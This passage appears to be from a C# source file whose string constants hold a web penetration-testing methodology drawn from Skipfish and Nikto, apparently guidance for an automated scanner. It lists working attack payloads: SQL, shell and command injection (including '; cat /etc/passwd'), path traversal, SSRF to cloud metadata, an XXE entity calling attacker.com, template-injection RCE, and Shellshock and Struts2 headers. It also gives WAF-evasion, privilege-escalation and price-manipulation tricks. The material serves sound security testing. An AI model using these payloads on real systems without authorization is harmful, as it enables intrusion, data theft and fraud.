If response time is 200ms or 6000ms → NOT vulnerable (coincidence or timeout)
```

**XSS - Unique Tag Verification:**
```
1. Generate unique marker: skipfish_xss_7f3a2b
2. Inject: <script>skipfish_xss_7f3a2b</script>
3. Check response: does the EXACT marker appear unescaped?

- If marker appears as-is in HTML → XSS CONFIRMED
- If marker appears encoded (&lt;script&gt;) → Properly escaped, no XSS
```

**False Positive Prevention:**
1. **Pre-screen parameters**: Send dummy value first. If responses vary randomly, skip injection tests
2. **Require convergent evidence**: Timing + content match, not just one indicator
3. **Compare with baseline**: Always establish normal behavior first
4. **Check response stability**: If page changes every request, differential testing won't work

### Skipfish Complete Test Battery (From Source Code)

**These are the ACTUAL tests Skipfish runs - implement them systematically:**

#### SQL Injection (10 requests per parameter)
```
For STRING parameters:
  0: 9-8              (arithmetic test 1)
  1: 8-7              (arithmetic test 2 - should match 0)
  2: 9-1              (arithmetic test 3 - should differ if SQLi)
  3: [orig]\'""       (backslash-escaped quotes)
  4: [orig]'""        (raw quotes)
  5: [orig]\\'\\""    (double-backslash quotes)
  6: 9 - 1            (spaced arithmetic)
  7: 9 1 -            (broken syntax - should differ from 6)
  8: [orig]''''""""   (PHP-style doubled quotes)
  9: [orig]'""'""'""'"" (alternating quotes)

For NUMERIC parameters:
  0: [orig]-0         (subtract zero)
  1: [orig]-0-0       (double subtract)
  2: [orig]-0-9       (subtract nine - different result)

DETECTION LOGIC:
- If response(0) == response(1) AND response(1) != response(2) → ARITHMETIC SQLi
- If response(1) == response(6) AND response(6) != response(7) → SPACED ARITHMETIC SQLi
- If response(3) == response(4) AND response(4) != response(5) → QUOTE ESCAPE SQLi
- If response(4) == response(9) AND response(8) != response(9) → DOUBLED QUOTE SQLi

ALSO TEST HEADERS (same payloads):
- User-Agent: sfish\'\""
- Referer: sfish\'\""
- Accept-Language: sfish\'\"",en
```

#### Shell Injection (12 requests per parameter)
```
Test with backtick command execution:
  0: [orig]`true`     (returns nothing, exit 0)
  1: [orig]`false`    (returns nothing, exit 1)
  2: [orig]`uname`    (returns system name)

With double quotes:
  3: [orig]""`true`""
  4: [orig]""`false`""
  5: [orig]""`uname`""

With single quotes:
  6: [orig]'`true`'
  7: [orig]'`false`'
  8: [orig]'`uname`'

Replace original value entirely:
  9: `true`
  10: `false`
  11: `uname`

DETECTION LOGIC:
- If response(`true`) == response(`false`) AND != response(`uname`) → SHELL INJECTION
- Reason: true/false return nothing, uname returns actual output
- Test all quote contexts to find which escapes work
```

#### XSS Detection (4+ requests per parameter)
```
Generate UNIQUE tag for each request: <sfish_xss_[random_hex]>

  0: [orig]<unique_tag>         (in parameter value)
     + same tag in Referer header
  1: <unique_tag>.htaccess.aspx (trigger error page XSS)
  2: Referer + User-Agent headers only (test header reflection)
  3: Host header injection (stored XSS in logs)
  4+: Each cookie value (one at a time to preserve session)

DETECTION LOGIC:
- If unique tag appears UNESCAPED in response → XSS CONFIRMED
- Tag should NOT appear as &lt;sfish_xss...&gt;
- Check HTML context: inside tag, attribute, script block
```

#### XSSI Detection (JavaScript Inclusion)
```
For JavaScript responses (content-type: application/javascript):
  1: Send request WITH cookies
  2: Send SAME request WITHOUT cookies

DETECTION LOGIC:
- If responses differ → Session-dependent JavaScript
- Extra severity if no 'function', 'if', 'for', 'while' keywords
  → Likely dynamic JSON data, not static script
- Risk: attacker can <script src=""victim.js""> to steal data
```

#### Integer Overflow (9 requests per numeric parameter)
```
  0: -0000012345      (negative baseline with leading zeros)
  1: -2147483649      (below INT_MIN)
  2: -2147483648      (INT_MIN exactly)
  3: 0000012345       (positive baseline with leading zeros)
  4: 2147483647       (INT_MAX - 1)
  5: 2147483648       (INT_MAX overflow)
  6: 4294967295       (UINT_MAX - 1)
  7: 4294967296       (UINT_MAX overflow)
  8: 0000023456       (validation - should differ from 3)

DETECTION LOGIC:
- First check: response(3) must != response(8) - confirms numeric handling
- If response(0) != response(1) or response(2) → Negative overflow
- If response(3) != response(4,5,6,7) → Positive overflow
```

#### OGNL/Expression Language Injection (2 requests)
```
For parameter named 'foo':
  0: [0]['foo']=value  (OGNL array notation with original name)
  1: [0]['sfish']=value (OGNL array notation with different name)

DETECTION LOGIC:
- If response(0) == original AND response(1) differs → OGNL INJECTION
- Reason: [0]['foo'] should resolve to same as foo if OGNL parsed
- Common in Struts2, Spring MVC, other Java frameworks
```

#### LFI/Path Traversal (48 requests per parameter)
```
For each traversal pattern (../../../etc/passwd, etc.):
  - No encoding
  - Path encoding (%2e%2e%2f)
  - Double path encoding (%252e%252e%252f)
  - Null byte + extension (%00.js)

Java-specific (WEB-INF disclosure):
  /WEB-INF/web.xml
  /../WEB-INF/web.xml
  /../../WEB-INF/web.xml
  (continue with 8 levels of traversal)

  Each with encoding variants:
  - Plain: /WEB-INF/web.xml
  - Encoded: %2fWEB-INF%2fweb%2exml
  - Null byte: %2fWEB-INF%2fweb%2exml%00.js

DETECTION: Check response for /etc/passwd content, web.xml content, etc.
```

#### Page Similarity Algorithm (CRITICAL for all differential tests)
```
Skipfish uses FINGERPRINTING, not exact string matching:

1. Tokenize response by whitespace and special chars (<>""'&:\)
2. Bucket word lengths into FP_SIZE buckets (hash)
3. Compare buckets with TOLERANCE (allows dynamic content)

Two pages are ""same"" if:
- Same HTTP status code
- Same has_text flag
- Word-length distribution within tolerance threshold

This means dynamic timestamps, session IDs don't break comparison!
Implement similar fuzzy matching for reliable differential testing.
```

### HTTP Parameter Pollution (HPP) & Mass Assignment

**HPP exploits inconsistent handling of duplicate parameters across different servers.**

#### Server Behavior Matrix (CRITICAL - Different servers handle duplicates differently!)
```
| Server/Framework        | Behavior              | Example: ?color=red&color=blue |
|------------------------|----------------------|-------------------------------|
| ASP.NET / IIS          | Concatenate with ,   | color = ""red,blue""            |
| ASP / IIS              | Concatenate with ,   | color = ""red,blue""            |
| PHP / Apache           | LAST value only      | color = ""blue""                |
| PHP / Zeus             | LAST value only      | color = ""blue""                |
| JSP / Tomcat           | FIRST value only     | color = ""red""                 |
| Servlet / Apache       | FIRST value only     | color = ""red""                 |
| Node.js / Express      | FIRST value only     | color = ""red""                 |
| Python / Zope          | Array/List           | color = ['red','blue']        |
| Perl / CGI             | FIRST value only     | color = ""red""                 |
| IBM Lotus Domino       | LAST value only      | color = ""blue""                |
```

#### HPP Testing Methodology (3-Request Approach)
```
For each parameter, send 3 requests and COMPARE responses:

Request 1 (Baseline):
  GET /page?param=original

Request 2 (Tampered):
  GET /page?param=HPP_TEST_MARKER

Request 3 (Polluted):
  GET /page?param=original&param=HPP_TEST_MARKER

ANALYSIS:
- If Response(3) matches Response(1) → Server uses FIRST value
- If Response(3) matches Response(2) → Server uses LAST value
- If Response(3) is different from both → Server concatenates or has special handling
- If Response(3) causes error → Potential vulnerability (parsing confusion)
```

#### HPP Attack Vectors
```
1. WAF BYPASS via Parameter Splitting:
   Blocked:  ?search=<script>alert(1)</script>
   Bypassed: ?search=<script>alert&search=(1)</script>

   If WAF checks individual params but backend concatenates → bypass!

2. AUTHENTICATION BYPASS:
   Original:  ?user=attacker&role=user
   Polluted:  ?user=attacker&role=user&role=admin

   If validation uses FIRST role but execution uses LAST → privilege escalation!

3. PRICE MANIPULATION:
   Original:  ?item=123&price=100
   Polluted:  ?item=123&price=100&price=1

   If validation checks first price but charge uses last → pay $1 instead of $100!

4. VOTE/RATING MANIPULATION:
   Original:  ?vote=1
   Polluted:  ?vote=1&vote=1&vote=1&vote=1&vote=1

   If each param processed separately → multiple votes!
```

#### Server-Side Parameter Pollution (SSPP)
```
When your input is used to construct a backend request:

QUERY STRING INJECTION:
  Input: username=admin%26isAdmin=true
  Backend constructs: /api?username=admin&isAdmin=true

  Use URL-encoded & (%26) to inject additional parameters!

TRUNCATION via #:
  Input: username=admin%23
  Backend constructs: /api?username=admin# (rest truncated)

  Use URL-encoded # (%23) to truncate server-side query!

PATH TRAVERSAL in REST:
  Input: name=peter%2f..%2fadmin
  Backend constructs: /api/users/peter/../admin

  Use URL-encoded / (%2f) to traverse API paths!
```

#### Mass Assignment / Parameter Binding
```
1. GET the object to see all fields:
   GET /api/user/123
   Response: {""id"":123, ""name"":""test"", ""role"":""user"", ""isAdmin"":false}

2. Try adding hidden fields to state-changing requests:
   PATCH /api/user/123
   Body: {""name"":""test"", ""isAdmin"":true}

   If ""isAdmin"" is bound without validation → privilege escalation!

COMMON HIDDEN FIELDS TO TRY:
  - isAdmin, is_admin, admin
  - role, roles, user_role
  - verified, is_verified, email_verified
  - active, is_active, enabled
  - permissions, access_level
  - price, discount, chosen_discount
  - balance, credits, points
  - created_at, updated_at (timestamp manipulation)
  - id, user_id, owner_id (IDOR via mass assignment)
```

#### Client-Side HPP
```
Test if user input appears in URLs or form actions:

INPUT: test%26injected=value

CHECK FOR:
- In href attributes: <a href=""/page?q=test&injected=value"">
- In src attributes: <img src=""/img?id=test&injected=value"">
- In form actions: <form action=""/submit?ref=test&injected=value"">
- In JavaScript: var url = ""/api?param=test&injected=value"";

If %26 gets decoded to & in any attribute → Client-side HPP!
```

### Command Injection Payloads
```
; ls
| ls
`ls`
$(ls)
& ls
&& ls
|| ls
; cat /etc/passwd
| cat /etc/passwd
; whoami
; id
; uname -a
```

### Path Traversal Payloads
```
../../../etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
....//....//....//etc/passwd
..%252f..%252f..%252fetc/passwd
/etc/passwd%00.jpg
....\/....\/....\/etc/passwd
```

### SSRF Payloads
**Internal IPs:**
```
http://127.0.0.1
http://localhost
http://0.0.0.0
http://[::1]
http://127.1
http://127.0.1
```

**Cloud Metadata:**
```
http://169.254.169.254/latest/meta-data/
http://metadata.google.internal/
http://169.254.169.254/metadata/v1/
```

**Protocol Smuggling:**
```
file:///etc/passwd
gopher://127.0.0.1:25/
dict://127.0.0.1:11211/
```

### XXE Payloads
```xml
<?xml version=""1.0""?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM ""file:///etc/passwd"">]>
<foo>&xxe;</foo>

<?xml version=""1.0""?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM ""http://attacker.com/xxe"">]>
<foo>&xxe;</foo>
```

### Template Injection Payloads
**Detection:**
```
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
*{7*7}
```

**Jinja2/Twig:**
```
{{config}}
{{self.__class__.__mro__[2].__subclasses__()}}
```

**Freemarker:**
```
${""freemarker.template.utility.Execute""?new()(""id"")}
```

### JWT Attack Payloads
**Algorithm None:**
```
{""alg"":""none""}
{""alg"":""None""}
{""alg"":""NONE""}
```

**Key Confusion:**
Change RS256 to HS256, sign with public key as secret.

### Header Injection Payloads
**Host Header:**
```
Host: evil.com
X-Forwarded-Host: evil.com
X-Host: evil.com
```

**CRLF:**
```
%0d%0aHeader-Injection:true
%0d%0a%0d%0a<script>alert(1)</script>
```
";

    /// <summary>
    /// Technology-specific testing guidance.
    /// </summary>
    public static string GetTechSpecificTests() => @"
### Skipfish Advanced Techniques

#### Format String Detection (2 requests)
```
  0: sfish%dn%dn%dn%dn%dn%dn%dn%dn
  1: sfish%nd%nd%nd%nd%nd%nd%nd%nd

DETECTION: If responses differ OR contain memory addresses (0x...) → FORMAT STRING
Note: %n writes to memory, %d reads - dangerous on vulnerable systems
```

#### Parameter Behavior Profiling (BH_CHECKS requests)
```
Before running injection tests, determine if parameter MATTERS:

  1. Send multiple requests with SAME value
  2. Send request with DIFFERENT value
  3. Send request with EMPTY value
  4. Send request with VERY LONG value

If ALL responses are identical → ""bogus_par"" - skip deep testing
If responses ALWAYS vary randomly → ""res_varies"" - skip differential tests
Only test parameters that show consistent, predictable behavior
```

#### IPS/WAF Detection
```
Send known-bad payload that should trigger IPS:
  ../../../../../../etc/passwd&.asp

If response is blocked/403/connection reset:
  - Note IPS is active
  - Switch to evasion techniques
  - Use encoding, case variation, etc.
```

#### Header Injection Testing (Response Splitting)
```
  0: [orig]\r\nHeader: injected
  1: [orig]%0d%0aHeader: injected

DETECTION: If response contains ""Header: injected"" in actual headers → CRLF INJECTION
Risk: Can inject Set-Cookie, Content-Type, etc.
```

#### Redirect/Open Redirect Testing (5 requests)
```
  0: //evil.com
  1: //evil.com/
  2: ///evil.com
  3: \\evil.com
  4: /\evil.com

DETECTION: Check Location header - if redirects to evil.com → OPEN REDIRECT
Also check: javascript:, data:, vbscript: schemes
```

#### XML Injection Testing
```
  0: [orig]<sfish/>
  1: [orig]<sfish>test</sfish>

DETECTION: If XML parsing error OR tag appears in response → XML INJECTION
Follow up with XXE payloads if XML is processed
```

### Nikto Scanner Methodology (From Source Code)

**Nikto is a comprehensive web scanner with 7000+ vulnerability checks. Key methodology:**

#### Vulnerability Test Database Format
```
Each test entry contains:
- Test-ID: Unique identifier
- References: CVE, external references
- Tuning Type: Category (see below)
- URI: Path to test (supports @CGIDIRS variable)
- HTTP Method: GET/POST/PUT/DELETE
- Match 1/Or/And: Strings to match for vulnerability
- Fail 1/2: Strings that indicate NOT vulnerable
- Summary: Description of the finding
- HTTP Data: POST body if needed
- Headers: Custom headers to send

TUNING CATEGORIES:
  0: File Upload vulnerabilities
  1: Interesting File / Seen in logs
  2: Misconfiguration / Default File
  3: Information Disclosure
  4: Injection (XSS/Script/HTML)
  5: Remote File Retrieval - Inside Web Root
  6: Denial of Service
  7: Remote File Retrieval - Server Wide
  8: Command Execution / Remote Shell
  9: SQL Injection
  a: Authentication Bypass
  b: Software Identification
  c: Remote Source Inclusion
  d: WebService
  e: Administrative Console
  f: XML Injection
```

#### Shellshock Detection (CVE-2014-6271, CVE-2014-6278)
```perl
# Actual payload from nikto_shellshock.plugin:
User-Agent: () { :; }; echo 93e4r0-cve-2014-6271: true;echo;echo;
Referer: () { _; } >_[$($())] { echo 93e4r0-cve-2014-6278: true; echo;echo; }

Test against: /cgi-bin/*, /, and @SHELLSHOCK variable paths

DETECTION:
- Check response header for 'nikto-added-cve-XXXX: true'
- Check response body for '93e4r0-cve-XXXX: true'
```

#### Struts2 RCE Detection (CVE-2017-5638 ""Strutshock"")
```perl
# Actual payload from nikto_strutshock.plugin:
Content-Type: %{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse']
  .addHeader('Nikto-Added-CVE-2017-5638',7*6)}.multipart/form-data

Test against: @STRUTSACTIONS paths (.action, .do files)

DETECTION: Check if response header 'nikto-added-cve-2017-5638' equals '42' (7*6)
```

#### HTTP Method Testing (PUT/DELETE)
```perl
# From nikto_put_del_test.plugin:
1. Generate random filename: /nikto-test-[8-random-chars].html
2. PUT request with body: ""This was a Nikto test.""
3. If 201 response, GET the file back
4. If content matches ""This was a Nikto test"" → PUT ENABLED
5. DELETE the file
6. GET again - if content gone → DELETE ENABLED
```

#### Favicon Fingerprinting
```perl
# From nikto_favicon.plugin:
1. Fetch /favicon.ico, /favicon.gif, /favicon.png
2. Also check /favicons/ directory
3. Parse HTML for <link> tags with icon references
4. MD5 hash the favicon content
5. Match against db_favicon database

Example hashes:
  4987120f4fb1dc454f889e8c92f6dabe → Google Web Server
  c0dc2e457e05c2ce0a99886ec1048d77 → Platform Computing Console
  92d0841188d40b6fef294cf53a8addd7 → cPanel webmail
  9afa5d60e5ef15dc75d7662e418cac72 → QNAP TurboNAS
  773669c6c97d65ac5ede9e8ea6b47116 → Plex Media Server
  d577e9569381685b30feae22484c8344 → ZNC IRC Bouncer
```

#### Header Security Analysis
```perl
# From nikto_headers.plugin:

INTERNAL IP DETECTION:
- Scan all response headers for RFC-1918 IPs
- Report if IP differs from target IP
- Check: X-Forwarded-For, Via, X-Real-IP, etc.

ETAG INODE DISCLOSURE (CVE-2003-1418):
- Parse ETag header format: ""inode-size-mtime""
- Split by '-' and check for 3 hex fields
- Extract inode number, file size, modification time
- Example: ""1234a-5678-9abcd"" reveals filesystem info

MISSING SECURITY HEADERS:
- X-Frame-Options (clickjacking)
- X-Content-Type-Options (MIME sniffing)
- Content-Security-Policy
- Strict-Transport-Security
```

#### SSL/TLS Certificate Validation
```perl
# From nikto_ssl.plugin:
1. Extract CN from ssl_cert_subject
2. Extract altnames from ssl_cert_altnames
3. Compare against target hostname
4. Handle wildcard certs (*.example.com)
5. Report: hostname mismatch, wildcard usage
```

#### Content Search Patterns (Sensitive Data Detection)
```
# From db_content_search - regex patterns run on every response:

Directory Listing:
  [iI]ndex [oO]f \/

PHP Include Errors (LFI/RFI indicator):
  Warning(?:<\/b>)?:\s+(?:include|require)(?:_once)?\(
  failed to open stream: No such file or directory in (?:<b>)?(?:[a-zA-Z]:\\|\/)

Database Connection Strings:
  mysql_p?connect\(
  pgp_p?connect\(
  sqlite_p?open\(
  mssql_p?connect\(

Path Disclosure:
  Call to undefined function.*\(\) in \/

phpinfo() Output:
  makes use of the Zend Scripting Language

Database Errors:
  SQLSTATE\[

Backdoor Detection:
  404-server!!              (meuhy.php backdoor)
  Brazilians Defacers       (HackerBrasilll defacement)

Version Disclosure:
  [Tt]omcat\s[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}
```

#### Test Paths and Variables
```
Nikto expands variables in test URIs:
  @CGIDIRS   → /cgi-bin/, /cgi/, /cgi-local/, etc.
  @ADMIN     → /admin/, /administrator/, /manager/, etc.
  @NUKE      → /modules/, /themes/, /blocks/ (PHP-Nuke paths)
  @SHELLSHOCK → Common CGI script names
  @STRUTSACTIONS → .action, .do files

Example test expansion:
  URI: @CGIDIRScart32.exe
  Tests: /cgi-bin/cart32.exe, /cgi/cart32.exe, /cgi-local/cart32.exe...
```

## Technology-Specific Testing

### ASP.NET / .NET Core
- Check for ViewState tampering (__VIEWSTATE)
- Test for padding oracle (ScriptResource.axd, WebResource.axd)
- Look for .config file exposure (web.config)
- Test for mass assignment in model binding
- Check for insecure deserialization (BinaryFormatter, ObjectStateFormatter)

### PHP
- Test for LFI/RFI (include, require)
- Check for PHP object injection (unserialize)
- Test type juggling (== vs ===)
- Look for exposed .php~ backup files
- Test for preg_replace /e modifier (RCE)

### Java / Spring
- Test for Expression Language injection (Spring EL, OGNL)
- Check for XXE in XML parsers
- Test for deserialization (Java serialized objects)
- Look for Spring Actuator endpoints (/actuator/*)
- Test for Log4Shell (log4j RCE)

### Node.js / Express
- Test for prototype pollution
- Check for eval() with user input
- Test for SSRF in request libraries
- Look for npm package vulnerabilities
- Test for NoSQL injection in MongoDB

### Python / Django / Flask
- Test for SSTI (Jinja2, Mako)
- Check for pickle deserialization
- Test for command injection in os.system/subprocess
- Look for debug mode enabled
- Test for YAML deserialization attacks

### Ruby on Rails
- Test for mass assignment
- Check for YAML deserialization
- Test for SQL injection in .where()
- Look for secret_key_base exposure
- Test for render file path traversal

### WordPress
- Check for vulnerable plugins (wpscan)
- Test xmlrpc.php for brute force
- Look for wp-config.php exposure
- Test for user enumeration (?author=1)
- Check REST API exposure (/wp-json/wp/v2/users)

### GraphQL
- Test for introspection query
- Check for authorization on nested queries
- Test for batching attacks
- Look for field suggestions in errors
- Test for DoS via deeply nested queries

### WebSocket
- Test for CSWSH (Cross-Site WebSocket Hijacking)
- Check for missing origin validation
- Test for injection in WS messages
- Look for sensitive data in WS traffic
";
}
